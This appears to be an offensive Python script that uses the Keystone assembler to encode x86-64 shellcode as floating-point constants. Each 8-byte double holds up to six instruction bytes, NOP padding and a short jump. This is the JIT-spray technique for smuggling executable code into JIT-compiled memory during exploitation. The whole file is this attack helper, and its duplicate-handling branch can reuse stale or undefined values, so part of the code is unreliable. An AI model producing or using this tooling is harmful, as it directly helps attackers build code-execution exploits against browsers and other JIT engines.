from keystone import *
import struct

def get_floats_from_asm(asm_code, jump_distance):
    ks = Ks(KS_ARCH_X86, KS_MODE_64)
    floats = []
    
    if isinstance(asm_code, str):
        lines = [l.strip() for l in asm_code.split('\n') if l.strip()]
    else:
        lines = [l.strip() for l in asm_code if l.strip()]
    
    print(f"[+] Processing {len(lines)} instructions...")
    print("shellcode = [")
    
    seen_floats = set()
    
    for line in lines:
        try:
            nops_prefix = ""
            success = False
            
            for attempt in range(6):
                current_line = nops_prefix + line
                
                encoding, count = ks.asm(current_line)
                if not encoding:
                    print(f"    # [-] Failed to compile: {current_line}")
                    break
                    
                if len(encoding) > 6:
                    if attempt > 0:
                         encoding, count = ks.asm(line)
                    else:
                         print(f"    # [!] Warning: Instruction '{line}' too long ({len(encoding)} bytes).")
                    break

                padded_encoding = list(encoding)
                while len(padded_encoding) < 6:
                    padded_encoding.append(0x90)
                    
                # Short Jump (0xEB) + Distance
                padded_encoding.append(0xEB)
                padded_encoding.append(jump_distance)
                
                # Convert 8 bytes to double float
                byte_data = bytes(padded_encoding)
                float_val = struct.unpack('d', byte_data)[0]
                
                if float_val not in seen_floats:
                    seen_floats.add(float_val)
                    floats.append(float_val)
                    
                    hex_bytes_str = ",".join(f"0x{b:02x}" for b in byte_data)
                    print(f"    {hex_bytes_str}, # {line:<30}")
                    success = True
                    break
                else:
                    nops_prefix += "nop; "
            
            if not success:
                if attempt > 0 and len(encoding) > 6:
                     encoding, count = ks.asm(line)
                     while len(encoding) < 6: encoding.append(0x90)
                     encoding.append(0xEB)
                     encoding.append(jump_distance)
                     byte_data = bytes(encoding)
                     float_val = struct.unpack('d', byte_data)[0]
                     
                floats.append(float_val)
                hex_bytes_str = ",".join(f"0x{b:02x}" for b in byte_data)
                print(f"    {hex_bytes_str}, # {line:<30} (DUPLICATE)")
            
        except Exception as e:
            print(f"    # [-] Error compiling '{line}': {e}")
            
    print("]")
    return floats
